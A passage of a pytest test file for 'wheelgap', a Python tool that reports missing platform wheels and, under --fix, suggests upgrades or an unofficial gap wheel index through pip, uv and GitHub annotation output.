    md = "\n".join(gapwheels.markdown_lines([_fill("pdm", "pdm.lock")], False))
    assert f"`pdm.lock` pins each file, so add `{INDEX}` as an index" in md and "--extra-index-url" not in md


def test_dev_group_package_is_listed_where_its_parent_is_not_in_project_dependencies():
    text = "\n".join(gapwheels.text_lines([_fill("uv", "uv.lock", ["(dev group)", "pytest-thing", "x"])], False))
    assert 'also list "x" where pytest-thing is (the same dependencies, dependency group or extra)' in text
    assert "[project] dependencies" not in text


def test_the_same_target_from_two_inputs_is_listed_once():
    lines = gapwheels.text_lines([_fill("requirements", "a.txt"), _fill("requirements", "b.txt")], False)
    assert "  x 1: win-arm64" in lines
    assert lines.count("  add to the x==1 line:") == 1 and sum("--hash=" in line for line in lines) == 1


def test_no_binary_package_isnt_blamed_on_its_origin(capsys, fake_pypi, gap_wheels, tmp_path):
    gap_wheels.add("nowheels", "0.9", FT_WHEEL)
    req = tmp_path / "requirements.txt"
    req.write_text("--no-binary nowheels\nnowheels==0.9\n", encoding="utf-8")
    _, data, err = gap_wheels_json(capsys, str(req), "-p", "3.14t", "-t", "win-arm64", "--fix")
    assert data["gap_wheels"] == [] and "can't tell they come from PyPI" not in err


def test_uv_way_for_a_script_goes_in_its_script_block(capsys, fake_pypi, gap_wheels, tmp_path):
    gap_wheels.add("nowheels", "0.9", FT_WHEEL)
    script = tmp_path / "example.py"
    script.write_text('# /// script\n# dependencies = ["nowheels==0.9"]\n# ///\nprint("hi")\n', encoding="utf-8")
    args = [str(script), "-p", "3.14t", "-t", "win-arm64"]
    code_plain, out_plain, _ = run(capsys, *args)
    code, out, _ = run(capsys, *args, "--fix")
    assert code == code_plain == 1
    assert out.removeprefix(without_fix_hint(out_plain)) == (
        "\n"
        f"{summary(1, 0, 1, 0)}\n"
        "\n"
        f"{gapwheels.HEAD}\n"
        "  nowheels 0.9: win-arm64\n"
        "\n"
        "To install them with uv run, add this at the end of example.py's # /// script block:\n"
        "\n"
        "# [[tool.uv.index]]\n"
        '# name = "wheelgap"\n'
        f'# url = "{INDEX}"\n'
        "# explicit = true\n"
        "#\n"
        "# [tool.uv.sources]\n"
        '# nowheels = { index = "wheelgap" }\n'
        "\n"
        f"{gapwheels.SCRIPT_MERGE}\n"
        "\n"
        "How these wheels are built and checked: https://wheelgap.github.io/wheels/\n"
    )
    # No lockfile advice and no pip line: uv run reads the block.
    assert "pins each file" not in out and "lock again" not in out and "--extra-index-url" not in out


def script_lock(registry="https://pypi.org/simple"):
    """A lock as `uv lock --script example.py` writes it: the script lists parent, which brings in nowheels."""
    return (
        'version = 1\nrevision = 3\nrequires-python = ">=3.12"\n\n[manifest]\nrequirements = [{ name = "parent" }]\n\n'
        f'[[package]]\nname = "parent"\nversion = "1"\nsource = {{ registry = "{registry}" }}\n'
        'dependencies = [{ name = "nowheels" }]\n'
        'wheels = [{ url = "https://files.example/parent-1-py3-none-any.whl" }]\n\n'
        f'[[package]]\nname = "nowheels"\nversion = "0.9"\nsource = {{ registry = "{registry}" }}\n'
        'sdist = { url = "https://files.example/nowheels-0.9.tar.gz" }\n'
    )


def test_uv_way_for_a_script_lock_goes_in_the_scripts_block(capsys, fake_pypi, gap_wheels, tmp_path):
    # A pyproject.toml beside it is another project's: uv run doesn't take the script's sources from it.
    gap_wheels.add("nowheels", "0.9", FT_WHEEL)
    (tmp_path / "pyproject.toml").write_text('[project]\nname = "app"\nversion = "0"\n', encoding="utf-8")
    lock = tmp_path / "example.py.lock"
    lock.write_text(script_lock(), encoding="utf-8")
    args = [str(lock), "-p", "3.14t", "-t", "win-arm64"]
    code_plain, out_plain, _ = run(capsys, *args)
    code, out, _ = run(capsys, *args, "--fix")
    assert code == code_plain == 1
    assert out.removeprefix(without_fix_hint(out_plain)) == (
        "\n"
        f"{summary(1, 0, 1, 0)}\n"
        "\n"
        f"{gapwheels.HEAD}\n"
        "  nowheels 0.9: win-arm64\n"
        "\n"
        "To install them with uv run, add this at the end of example.py's # /// script block, then run "
        f"uv lock --script {tmp_path / 'example.py'}:\n"
        "\n"
        "# [[tool.uv.index]]\n"
        '# name = "wheelgap"\n'
        f'# url = "{INDEX}"\n'
        "# explicit = true\n"
        "#\n"
        "# [tool.uv.sources]\n"
        '# nowheels = { index = "wheelgap" }\n'
        "\n"
        'uv only applies [tool.uv.sources] to a script\'s own dependencies, so also list "nowheels" in its '
        "dependencies.\n"
        f"{gapwheels.SCRIPT_MERGE}\n"
        "\n"
        "How these wheels are built and checked: https://wheelgap.github.io/wheels/\n"
    )
    assert "pyproject.toml" not in out and "pins each file" not in out and "--extra-index-url" not in out
    # Markdown, from the same parsed lock.
    (source,) = load_inputs([str(lock)])
    fill = _fill("uv")
    md = "\n".join(gapwheels.markdown_lines([gapwheels.Fill(fill.row, fill.target, fill.wheel, source)], False))
    assert f"`example.py`'s `# /// script` block, then run `uv lock --script {tmp_path / 'example.py'}`:" in md
    assert '- uv only applies `[tool.uv.sources]` to a script\'s own dependencies, so also list `"x"`' in md
    assert "`pyproject.toml`" not in md


def test_script_fix_says_to_list_a_transitive_package_and_renders_in_markdown():
    fill = _fill("script", "example.py", ["parent", "x"])
    fill.source.specs.append("parent>=1")
    text = gapwheels.text_lines([fill], False)
    assert "To install them with uv run, add this at the end of example.py's # /// script block:" in text
    assert '# x = { index = "wheelgap" }' in text
    assert (
        'uv only applies [tool.uv.sources] to a script\'s own dependencies, so also list "x" in its dependencies.'
    ) in text
    assert not any("pins each file" in line for line in text)
    md = "\n".join(gapwheels.markdown_lines([fill], False))
    assert "add this at the end of `example.py`'s `# /// script` block:\n\n```python\n# [[tool.uv.index]]\n" in md
    assert '- uv only applies `[tool.uv.sources]` to a script\'s own dependencies, so also list `"x"`' in md
    assert "pins each file" not in md
    fill.source.specs.append("x==1")  # listed in the block: no note
    assert not any("also list" in line for line in gapwheels.text_lines([fill], False))


def test_lock_advice_carries_the_private_index_caveat():
    assert gapwheels.LOCK_CAVEAT in gapwheels.text_lines([_fill("poetry", "poetry.lock")], False)


def test_explain_fix_hints_are_per_target_and_preserve_exit_code(capsys, fake_pypi, gap_wheels):
    gap_wheels.add("nowheels", "0.9", FT_WHEEL)
    base_code, base_out, _ = run(capsys, *NOWHEELS, "--explain")
    assert gap_wheels.calls == 0  # opt-in only
    code, output, _ = run(capsys, *NOWHEELS, "--explain", "--fix")
    assert code == base_code == 1
    assert (
        f"  gap wheel for win-arm64: {gapwheels.UNOFFICIAL}\n    pip install --extra-index-url {INDEX} nowheels==0.9\n"
    ) in output
    assert "not from the package's maintainers" in output
    code, data, _ = gap_wheels_json(capsys, *NOWHEELS, "--explain", "--fix")
    assert code == 1
    item = next(p for p in data["packages"] if p["name"] == "nowheels")
    assert item["gap_wheel"] == {
        "win-arm64": {
            "wheel": FT_WHEEL,
            "url": DOWNLOAD + FT_WHEEL,
            "sha256": "ab" * 32,
            "install": f"pip install --extra-index-url {INDEX} nowheels==0.9",
        }
    }
    assert gap_wheels.calls == 1  # second invocation uses the validated list cache

    _, plain_data, _ = gap_wheels_json(capsys, *NOWHEELS, "--explain")
    assert "gap_wheel" not in next(p for p in plain_data["packages"] if p["name"] == "nowheels")


@pytest.mark.parametrize(
    "name,version,wheel",
    [
        ("nowheels", "9.9", FT_WHEEL),
        ("other", "0.9", "other-0.9-cp314-cp314t-win_arm64.whl"),
        ("nowheels", "0.9", "nowheels-0.9-cp313-cp313-win_arm64.whl"),
    ],
)
def test_explain_fix_never_suggests_wrong_wheels(capsys, fake_pypi, gap_wheels, name, version, wheel):
    gap_wheels.add(name, version, wheel)
    _, data, _ = gap_wheels_json(capsys, *NOWHEELS, "--explain", "--fix")
    row = next(p for p in data["packages"] if p["name"] == "nowheels")
    assert row.get("gap_wheel") == {}


def test_explain_fix_unreadable_index_does_not_crash_or_guess(capsys, fake_pypi, gap_wheels):
    gap_wheels.doc = {"schema": 1, "wheels": "malformed"}
    code, data, err = gap_wheels_json(capsys, *NOWHEELS, "--explain", "--fix")
    assert code == 1
    assert data["packages"][0].get("gap_wheel") == {}
    assert "couldn't read the gap wheel list" in err


def test_gap_wheel_cache_opt_out_and_validation(capsys, fake_pypi, gap_wheels):
    gap_wheels.add("nowheels", "0.9", FT_WHEEL)
    run(capsys, *NOWHEELS, "--fix")
    run(capsys, *NOWHEELS, "--fix")
    assert gap_wheels.calls == 1
    run(capsys, *NOWHEELS, "--fix", "--no-cache")
    assert gap_wheels.calls == 2


def test_explain_fix_hint_once_per_release_naming_its_targets(capsys, fake_pypi, gap_wheels):
    gap_wheels.add("nowheels", "0.9", FT_WHEEL)
    gap_wheels.add("nowheels", "0.9", "nowheels-0.9-cp314-cp314t-win_amd64.whl")
    _, out, _ = run(capsys, "nowheels==0.9", "-p", "3.14t", "-t", "win-arm64,win-amd64", "--explain", "--fix")
    (line,) = [ln for ln in out.splitlines() if "gap wheel for" in ln]
    assert "win-arm64" in line and "win-amd64" in line
    assert out.count(f"pip install --extra-index-url {INDEX} nowheels==0.9") == 1


def test_explain_fix_hint_for_a_uv_lock_points_to_the_fix_section(capsys, fake_pypi, fixtures, gap_wheels):
    gap_wheels.add("puresdist", "1.0", "puresdist-1.0-cp314-cp314t-win_arm64.whl")
    args = [str(fixtures / "uvproj" / "uv.lock"), "-p", "3.14t", "-t", "win-arm64", "--explain", "--fix"]
    code, out, _ = run(capsys, *args)
    assert code == 1
    hint = f"  gap wheel for win-arm64: {gapwheels.UNOFFICIAL}\n    see the gap wheel section below for how to use it\n"
    assert out.count(hint) == 1
    assert out.index(hint) < out.index("To install them with uv, add this to pyproject.toml")
    assert "--extra-index-url" not in out and "pip install" not in out  # pip would ignore an index for a uv.lock
    _, data, _ = gap_wheels_json(capsys, *args)
    item = next(p for p in data["packages"] if p["name"] == "puresdist")
    assert item["gap_wheel"] == {
        "win-arm64": {
            "wheel": "puresdist-1.0-cp314-cp314t-win_arm64.whl",
            "url": DOWNLOAD + "puresdist-1.0-cp314-cp314t-win_arm64.whl",
            "sha256": "ab" * 32,
        }
    }


def test_a_corrupt_cached_gap_wheel_list_is_fetched_again(capsys, fake_pypi, gap_wheels, lookup_cache):
    gap_wheels.add("nowheels", "0.9", FT_WHEEL)
    run(capsys, *NOWHEELS, "--fix")
    assert gap_wheels.calls == 1
    entries = list(lookup_cache.glob("*.json"))
    assert entries
    for entry in entries:  # the list's entry among them; a corrupt pinned lookup is only looked up again
        entry.write_bytes(b"not json")
    code, out, err = run(capsys, *NOWHEELS, "--fix")
    assert gap_wheels.calls == 2
    assert code == 1 and "  nowheels 0.9: win-arm64\n" in out and UNREADABLE not in err


def test_no_cache_does_not_save_the_gap_wheel_list(capsys, fake_pypi, gap_wheels):
    gap_wheels.add("nowheels", "0.9", FT_WHEEL)
    run(capsys, *NOWHEELS, "--fix", "--no-cache")
    run(capsys, *NOWHEELS, "--fix")
    assert gap_wheels.calls == 2  # the --no-cache run saved nothing for this one to read
    run(capsys, *NOWHEELS, "--fix")
    assert gap_wheels.calls == 2  # but this one saved it


def test_cached_list_without_wheel_and_live_list_with_it_fetches_once(capsys, fake_pypi, gap_wheels, monkeypatch):
    from wheelgap import cache

    now = 1_700_000_000.0  # 2023-11-14 22:13:20 UTC
    monkeypatch.setattr(cache, "_now", lambda: now)

    gap_wheels.add("psycopg2", "2.9.11", "psycopg2-2.9.11-cp314-cp314t-win_arm64.whl")
    code, out, err = run(capsys, "psycopg2==2.9.11", "-p", "3.14t", "-t", "win-arm64", "--fix")
    assert gap_wheels.calls == 1
    assert "psycopg2 2.9.11: win-arm64" in out

    # Past the 5-minute recheck window, an empty-fill cached list refreshes once.
    now += cache.GAP_WHEELS_RECHECK_AGE + 60
    gap_wheels.add("nowheels", "0.9", FT_WHEEL)
    code, out, err = run(capsys, *NOWHEELS, "--fix")
    assert gap_wheels.calls == 2
    assert "nowheels 0.9: win-arm64" in out
    assert NOTHING_FITS not in err


def test_cached_list_recheck_window_for_empty_fill(capsys, fake_pypi, gap_wheels, monkeypatch):
    from wheelgap import cache

    now = 1_700_000_000.0  # 2023-11-14 22:13:20 UTC
    monkeypatch.setattr(cache, "_now", lambda: now)

    gap_wheels.add("psycopg2", "2.9.11", "psycopg2-2.9.11-cp314-cp314t-win_arm64.whl")
    _, _, err0 = run(capsys, *NOWHEELS, "--fix")
    assert gap_wheels.calls == 1
    assert "wheelgap: note: --fix: no wheel on the gap wheel list fetched at 22:13 UTC fills these gaps\n" in err0

    # 1 minute old: answers from cached list without fetching.
    now += 60
    _, _, err1 = run(capsys, *NOWHEELS, "--fix")
    assert gap_wheels.calls == 1
    assert "wheelgap: note: --fix: no wheel on the gap wheel list fetched at 22:13 UTC fills these gaps\n" in err1

    # --no-cache always fetches even within the 5-minute window.
    _, _, err_nocache = run(capsys, *NOWHEELS, "--fix", "--no-cache")
    assert gap_wheels.calls == 2
    assert (
        "wheelgap: note: --fix: no wheel on the gap wheel list fetched at 22:14 UTC fills these gaps\n" in err_nocache
    )

    # 6 minutes old (past GAP_WHEELS_RECHECK_AGE): fetches again and reports the fresh fetch time.
    now += 5 * 60
    _, _, err6 = run(capsys, *NOWHEELS, "--fix")
    assert gap_wheels.calls == 3
    assert "wheelgap: note: --fix: no wheel on the gap wheel list fetched at 22:19 UTC fills these gaps\n" in err6


def test_cached_list_that_fills_the_gap_makes_no_fetch(capsys, fake_pypi, gap_wheels):
    gap_wheels.add("nowheels", "0.9", FT_WHEEL)
    run(capsys, *NOWHEELS, "--fix")
    assert gap_wheels.calls == 1

    code, out, err = run(capsys, *NOWHEELS, "--fix")
    assert gap_wheels.calls == 1
    assert "nowheels 0.9: win-arm64" in out
    assert NOTHING_FITS not in err


def test_cached_list_without_wheel_and_failing_fetch_notes_cached_time(capsys, fake_pypi, gap_wheels, monkeypatch):
    import urllib.error

    from wheelgap import cache

    now = 1_700_000_000.0  # 2023-11-14 22:13:20 UTC
    monkeypatch.setattr(cache, "_now", lambda: now)

    gap_wheels.add("psycopg2", "2.9.11", "psycopg2-2.9.11-cp314-cp314t-win_arm64.whl")
    run(capsys, "psycopg2==2.9.11", "-p", "3.14t", "-t", "win-arm64", "--fix")
    assert gap_wheels.calls == 1

    now += cache.GAP_WHEELS_RECHECK_AGE + 60
    gap_wheels.doc = urllib.error.URLError("temporary failure")
    code, out, err = run(capsys, *NOWHEELS, "--fix")
    assert gap_wheels.calls == 2
    expected_note = (
        "wheelgap: note: --fix: no wheel on the gap wheel list fetched at 22:13 UTC fills these gaps; "
        "the list couldn't be refreshed"
    )
    assert expected_note in err
    assert UNREADABLE not in err

    # Even with -q, like the unreadable-list note: the index couldn't be asked, so this isn't "nothing fits".
    _, _, err_quiet = run(capsys, *NOWHEELS, "--fix", "-q")
    assert gap_wheels.calls == 3
    assert expected_note in err_quiet and UNREADABLE not in err_quiet


def test_online_fetches_the_list_even_when_the_cached_one_fills_the_gap(capsys, fake_pypi, gap_wheels):
    gap_wheels.add("nowheels", "0.9", FT_WHEEL)
    run(capsys, *NOWHEELS, "--fix")
    assert gap_wheels.calls == 1
    _, out, _ = run(capsys, *NOWHEELS, "--fix", "--online")
    assert gap_wheels.calls == 2 and "  nowheels 0.9: win-arm64\n" in out
    # --online doesn't read the cached list, so a failed fetch has no list to answer from.
    gap_wheels.doc = urllib.error.URLError("temporary failure")
    _, out, err = run(capsys, *NOWHEELS, "--fix", "--online")
    assert gap_wheels.calls == 3 and "  nowheels 0.9: win-arm64\n" not in out
    assert UNREADABLE in err and "fetched at" not in err


def test_cached_list_older_than_limit_is_fetched_again(capsys, fake_pypi, gap_wheels, monkeypatch):
    from wheelgap import cache

    now = 1_700_000_000.0
    monkeypatch.setattr(cache, "_now", lambda: now)

    gap_wheels.add("nowheels", "0.9", FT_WHEEL)
    run(capsys, *NOWHEELS, "--fix")
    assert gap_wheels.calls == 1

    now += cache.GAP_WHEELS_MAX_AGE - 60
    run(capsys, *NOWHEELS, "--fix")
    assert gap_wheels.calls == 1

    now += 120
    run(capsys, *NOWHEELS, "--fix")
    assert gap_wheels.calls == 2


SNIPPET = ["-p", "3.14t", "-t", "win-arm64", "--fix", "--print-gap-wheel-snippet"]
ABOUT = f"# Gap wheels are {gapwheels.UNOFFICIAL}: https://wheelgap.github.io/wheels/\n"


def test_print_gap_wheel_snippet_for_a_requirements_file(capsys, fake_pypi, gap_wheels, tmp_path):
    requirements = tmp_path / "requirements.txt"
    requirements.write_text("nowheels==0.9\n", encoding="utf-8")
    gap_wheels.add("nowheels", "0.9", FT_WHEEL)
    code, out, _ = run(capsys, str(requirements), *SNIPPET)
    assert code == 1  # the check's own exit code
    assert out == (
        "# requirements.txt (pip): add this line to it, or pass it to pip install.\n"
        f"{ABOUT}"
        "# fills: nowheels 0.9: win-arm64\n"
        f"# {gapwheels.PIP_CAVEAT}\n"
        f"--extra-index-url {INDEX}\n"
        "# If the requirements pin hashes, add these to the existing nowheels==0.9 line, keeping the hashes it has "
        f"(not as a line of their own, which pip won't use): --hash=sha256:{'ab' * 32}\n"
    )
    assert requirements.read_text(encoding="utf-8") == "nowheels==0.9\n"
    assert list(tmp_path.iterdir()) == [requirements]


def test_print_gap_wheel_snippet_for_package_names(capsys, fake_pypi, gap_wheels):
    gap_wheels.add("nowheels", "0.9", FT_WHEEL)
    code, out, _ = run(capsys, "nowheels==0.9", *SNIPPET)
    assert code == 1
    assert out.startswith(
        "# command line (pip): add this line to a requirements file, or pass it to pip install.\n"
        f"{ABOUT}"
        "# fills: nowheels 0.9: win-arm64\n"
    )
    assert f"\n--extra-index-url {INDEX}\n" in out


def test_print_gap_wheel_snippet_for_a_uv_lock(capsys, fixtures, gap_wheels):
    gap_wheels.add("puresdist", "1.0", "puresdist-1.0-cp314-cp314t-win_arm64.whl")
    gap_wheels.add("nativeext", "0.3", "nativeext-0.3-cp314-cp314t-win_arm64.whl")
    root = fixtures / "uvproj"
    original_lock = (root / "uv.lock").read_bytes()
    assert not (root / "pyproject.toml").exists()
    code, out, _ = run(capsys, str(root / "uv.lock"), *SNIPPET)
    assert code == 1
    assert out == (
        f"# {root / 'pyproject.toml'} (uv): add this, then run uv lock.\n"
        f"{ABOUT}"
        "# fills: nativeext 0.3: win-arm64\n"
        "# fills: puresdist 1.0: win-arm64\n"
        "[[tool.uv.index]]\n"
        'name = "wheelgap"\n'
        f'url = "{INDEX}"\n'
        "explicit = true\n"
        "\n"
        "[tool.uv.sources]\n"
        'nativeext = { index = "wheelgap" }\n'
        'puresdist = { index = "wheelgap" }\n'
        "# nativeext comes in through fastlib; uv only applies [tool.uv.sources] to direct dependencies, so also list "
        '"nativeext" where fastlib is (the same dependencies, dependency group or extra).\n'
        f"# {gapwheels.UV_MERGE}\n"
    )
    assert tomllib.loads(out)["tool"]["uv"]["sources"]["puresdist"] == {"index": "wheelgap"}
    assert (root / "uv.lock").read_bytes() == original_lock
    assert not (root / "pyproject.toml").exists()


def test_print_gap_wheel_snippet_is_empty_when_no_wheel_fits(capsys, fake_pypi, gap_wheels):
    gap_wheels.add("nowheels", "0.8", "nowheels-0.8-cp314-cp314t-win_arm64.whl")
    code, out, _ = run(capsys, "nowheels==0.9", *SNIPPET)
    assert code == 1 and out == ""


@pytest.mark.parametrize(
    ("inputs", "named"),
    [
        (lambda fixtures, tmp: [str(fixtures / "poetryproj" / "poetry.lock")], "poetry.lock"),
        (lambda fixtures, tmp: [str(tmp / "pyproject.toml")], "pyproject.toml"),
        (lambda fixtures, tmp: [str(tmp / "environment.yml")], "environment.yml"),
        (
            lambda fixtures, tmp: [str(tmp / "requirements.txt"), str(fixtures / "uvproj" / "uv.lock")],
            "requirements.txt, uv.lock",
        ),
    ],
)
def test_print_gap_wheel_snippet_refuses_other_inputs_before_any_lookup(
    capsys, fake_pypi, gap_wheels, fixtures, tmp_path, inputs, named
):
    gap_wheels.add("nowheels", "0.9", FT_WHEEL)
    (tmp_path / "pyproject.toml").write_text(
        '[project]\nname = "app"\nversion = "0"\ndependencies = ["nowheels==0.9"]\n', encoding="utf-8"
    )
    (tmp_path / "requirements.txt").write_text("nowheels==0.9\n", encoding="utf-8")
    (tmp_path / "environment.yml").write_text("dependencies:\n  - pip:\n    - nowheels==0.9\n", encoding="utf-8")
    code, out, err = run(capsys, *inputs(fixtures, tmp_path), *SNIPPET)
    assert code == 2 and out == ""
    assert err == (
        f"wheelgap: error: --print-gap-wheel-snippet has no snippet for {named}: it takes one uv.lock "
        "(not a script's), one requirements file or package names on the command line (--fix alone covers the others)\n"
    )
    assert gap_wheels.calls == 0 and fake_pypi == []  # decided from the inputs alone, so the same every run


def test_print_gap_wheel_snippet_refuses_a_script_lock(capsys, gap_wheels, tmp_path):
    gap_wheels.add("nowheels", "0.9", FT_WHEEL)
    lock = tmp_path / "example.py.lock"
    lock.write_text(script_lock(), encoding="utf-8")
    code, out, err = run(capsys, str(lock), *SNIPPET)
    assert code == 2 and out == ""
    assert "--print-gap-wheel-snippet has no snippet for example.py.lock: it takes one uv.lock (not a script's)" in err
    assert gap_wheels.calls == 0


@pytest.mark.parametrize(
    ("argv", "flag"),
    [
        (["nowheels==0.9", "--print-gap-wheel-snippet"], "needs --fix"),
        ([*NOWHEELS, "--fix", "--print-gap-wheel-snippet", "--json"], "--json"),
        ([*NOWHEELS, "--fix", "--print-gap-wheel-snippet", "--explain", "--conda-forge"], "--explain"),
        ([*NOWHEELS, "--fix", "--print-gap-wheel-snippet", "--all"], "--all"),
        ([*NOWHEELS, "--fix", "--print-gap-wheel-snippet", "--markdown"], "--markdown"),
        ([*NOWHEELS, "--fix", "--print-gap-wheel-snippet", "--junit", "out.xml"], "--junit"),
        ([*NOWHEELS, "--fix", "--print-gap-wheel-snippet", "--sarif", "out.sarif"], "--sarif"),
        ([*NOWHEELS, "--fix", "--print-gap-wheel-snippet", "--badge", "badge.json"], "--badge"),
        ([*NOWHEELS, "--fix", "--print-gap-wheel-snippet", "--github-annotations"], "--github-annotations"),
        ([*NOWHEELS, "--fix", "--print-gap-wheel-snippet", "--write-constraints", "c.txt"], "--write-constraints"),
        (["--from-log", "LOG", *SNIPPET], "--from-log"),
        (["--dist", "dist", *SNIPPET], "--dist"),
    ],
)
def test_print_gap_wheel_snippet_refused_combinations(capsys, gap_wheels, fixtures, argv, flag):
    argv = [str(fixtures / "pip25-two-failed.log") if a == "LOG" else a for a in argv]
    with pytest.raises(SystemExit) as error:
        cli.main(argv)
    assert error.value.code == 2
    err = capsys.readouterr().err
    assert "--print-gap-wheel-snippet" in err and flag in err
    assert gap_wheels.calls == 0


# --github-annotations --fix


def _annotations(text):
    return [line for line in text.splitlines() if line.startswith("::")]


def test_github_annotation_says_a_gap_wheel_fills_the_gap_with_the_pip_command(
    capsys, fake_pypi, gap_wheels, tmp_path, monkeypatch
):
    monkeypatch.setenv("GITHUB_WORKSPACE", str(tmp_path))
    gap_wheels.add("nowheels", "0.9", FT_WHEEL)
    (tmp_path / "requirements.txt").write_text("nowheels==0.9\nfastlib==2.0.0\n", encoding="utf-8")
    args = [str(tmp_path / "requirements.txt"), "-p", "3.14t", "-t", "win-arm64,win-amd64", "--github-annotations"]
    code_plain, out_plain, _ = run(capsys, *args)
    plain = _annotations(out_plain)
    assert plain == [
        "::error file=requirements.txt,line=2,title=fastlib 2.0.0%3A builds from source::"
        "fastlib 2.0.0 builds from source on win-arm64, win-amd64.",
        "::error file=requirements.txt,line=1,title=nowheels 0.9%3A builds from source::"
        "nowheels 0.9 builds from source on win-arm64, win-amd64.",
    ]
    assert gap_wheels.calls == 0
    code, out, _ = run(capsys, *args, "--fix")
    assert code == code_plain == 1
    assert (
        _annotations(out)
        == [
            plain[0],  # no fitting gap wheel: today's message
            # The level, title and line are the same; only win-arm64 has a gap wheel.
            plain[1] + " A gap wheel on wheelgap's gap wheel index fills win-arm64 (unofficial, built by wheelgap from "
            f"the PyPI sdist). Install it with: pip install --extra-index-url {INDEX} nowheels==0.9",
        ]
    )


def test_github_annotation_gap_wheel_pip_command_ends_with_the_version(
    capsys, fake_pypi, gap_wheels, tmp_path, monkeypatch
):
    monkeypatch.setenv("GITHUB_WORKSPACE", str(tmp_path))
    gap_wheels.add("nowheels", "0.9", FT_WHEEL)
    (tmp_path / "requirements.txt").write_text("nowheels==0.9\n", encoding="utf-8")
    args = [str(tmp_path / "requirements.txt"), "-p", "3.14t", "-t", "win-arm64", "--github-annotations", "--fix"]
    code, out, _ = run(capsys, *args)
    assert code == 1
    (line,) = _annotations(out)
    # Nothing after the version: a copied command must not end in a full stop pip would reject.
    assert line.endswith("nowheels==0.9")
    assert "Install it with: " in line
    text = line.split("Install it with: ", 1)[1]
    Requirement(text.split()[-1])  # raises if the last word is not a valid requirement


def test_github_annotation_gap_wheel_pip_command_is_last_for_a_file_outside_the_workspace(
    capsys, fake_pypi, gap_wheels, tmp_path, monkeypatch
):
    # A file GitHub can't show in the diff is named in the message, "(in FILE)". That comes before the gap wheel
    # sentence, so the pip command still ends the annotation (#609).
    (tmp_path / "repo").mkdir()
    (tmp_path / "elsewhere").mkdir()
    monkeypatch.setenv("GITHUB_WORKSPACE", str(tmp_path / "repo"))
    gap_wheels.add("nowheels", "0.9", FT_WHEEL)
    req = tmp_path / "elsewhere" / "requirements.txt"
    req.write_text("nowheels==0.9\n", encoding="utf-8")
    code, out, _ = run(capsys, str(req), "-p", "3.14t", "-t", "win-arm64", "--github-annotations", "--fix")
    assert code == 1
    (line,) = _annotations(out)
    assert line.startswith("::error title=")  # no file= property: it's outside the workspace
    assert " (in " in line and line.index(" (in ") < line.index(" A gap wheel on wheelgap's gap wheel index")
    assert line.endswith(f"Install it with: pip install --extra-index-url {INDEX} nowheels==0.9")


def test_github_annotation_for_a_uv_lock_points_to_the_logs_gap_wheel_section(
    capsys, fake_pypi, fixtures, gap_wheels, monkeypatch
):
    monkeypatch.setenv("GITHUB_WORKSPACE", str(fixtures))
    gap_wheels.add("puresdist", "1.0", "puresdist-1.0-cp314-cp314t-win_arm64.whl")
    args = [str(fixtures / "uvproj" / "uv.lock"), "-p", "3.14t", "-t", "win-arm64", "--github-annotations"]
    code_plain, out_plain, _ = run(capsys, *args)
    code, out, _ = run(capsys, *args, "--fix")
    assert code == code_plain == 1
    plain, fixed = _annotations(out_plain), _annotations(out)
    (was,) = [line for line in plain if "::puresdist 1.0 " in line]
    assert was.startswith("::error file=uvproj/uv.lock,line=43,title=puresdist 1.0%3A builds from source::")
    assert fixed == [
        line
        if line != was
        else was
        + " A gap wheel on wheelgap's gap wheel index fills win-arm64 (unofficial, built by wheelgap from the PyPI "
        "sdist); see the gap wheel section of the log for how to use it."
        for line in plain
    ]
    assert len(fixed) > 1 and "pip install" not in "".join(fixed) and "--extra-index-url" not in "".join(fixed)
    assert "To install them with uv, add this to pyproject.toml" in out  # the section the sentence points to


def test_github_annotation_warning_keeps_its_level_with_a_gap_wheel(capsys, fake_pypi, gap_wheels):
    gap_wheels.add("nowheels", "0.9", FT_WHEEL)
    args = [*NOWHEELS, "--fail-on", "missing", "--github-annotations"]
    code_plain, out_plain, _ = run(capsys, *args)
    code, out, _ = run(capsys, *args, "--fix")
    assert code == code_plain == 0
    (was,) = _annotations(out_plain)
    (now,) = _annotations(out)
    assert was.startswith("::warning title=nowheels 0.9%3A builds from source::")
    assert now == was + (
        " A gap wheel on wheelgap's gap wheel index fills win-arm64 (unofficial, built by wheelgap from the PyPI "
        f"sdist). Install it with: pip install --extra-index-url {INDEX} nowheels==0.9"
    )


# --fix, upgrade first: fixme (tests/conftest.py) has no wheel at 1.0; 1.3 adds a Windows on ARM one, 1.4 a Windows x64
# one too. The yanked 1.1, the pre-release 2.0rc1 and 1.2 (whose Requires-Python leaves 3.14 out) never count.
FIXME_WHEEL = "fixme-1.0-cp314-cp314t-win_arm64.whl"
BOTH_WINDOWS = ["-p", "3.14t", "-t", "win-arm64,win-amd64"]


def _fixme_requirements(tmp_path, text="fixme==1.0\nnowheels==0.9\n"):
    reqs = tmp_path / "requirements.txt"
    reqs.write_text(text, encoding="utf-8")
    return str(reqs)


def _fixme_gap_wheels(gap_wheels):
    gap_wheels.add("nowheels", "0.9", FT_WHEEL)
    gap_wheels.add("fixme", "1.0", FIXME_WHEEL)  # an upgrade fixes this cell too: the gap wheel is the fallback


def test_fix_leads_with_the_upgrade_and_keeps_the_exit_code(capsys, fake_pypi, gap_wheels, tmp_path):
    _fixme_gap_wheels(gap_wheels)
    reqs = _fixme_requirements(tmp_path)
    code_plain, out_plain, _ = run(capsys, reqs, *BOTH_WINDOWS)
    code, out, _ = run(capsys, reqs, *BOTH_WINDOWS, "--fix")
    assert code == code_plain == 1
    section = out.removeprefix(without_fix_hint(out_plain))
    assert section.startswith(
        "\n"
        f"{summary(4, 2, 1, 1, packages=2)}\n"
        "\n"
        "Upgrade: a newer official release has the wheel:\n"
        "  fixme 1.0 -> 1.4: win-arm64, win-amd64\n"
        "In requirements.txt, change the pins to fixme==1.4.\n"
        f"{fix.RESOLVE_NOTE}\n"
        "\n"
        "No fix yet:\n"
        "  nowheels 0.9: no newer release has a wheel for win-amd64\n"
        "\n"
        f"{gapwheels.FALLBACK_HEAD}\n"
        "  fixme 1.0: win-arm64 (if you can't upgrade fixme)\n"
        "  nowheels 0.9: win-arm64\n"
    )
    # The gap wheel stays installable for whoever can't upgrade: it's for the pinned version, so it never conflicts.
    assert f"  add to the fixme==1.0 line:\n    --hash=sha256:{'ab' * 32}\n" in section
    assert section.endswith("How these wheels are built and checked: https://wheelgap.github.io/wheels/\n")


@pytest.mark.parametrize(
    "targets,version",
    [
        # 1.1's only wheel is yanked and 1.2's Requires-Python excludes 3.14: the nearest is 1.3.
        (["-p", "3.14t", "-t", "win-arm64"], "1.3"),
        # 1.3 has no Windows x64 wheel; 2.0rc1's pure wheel is a pre-release, and the pin isn't one.
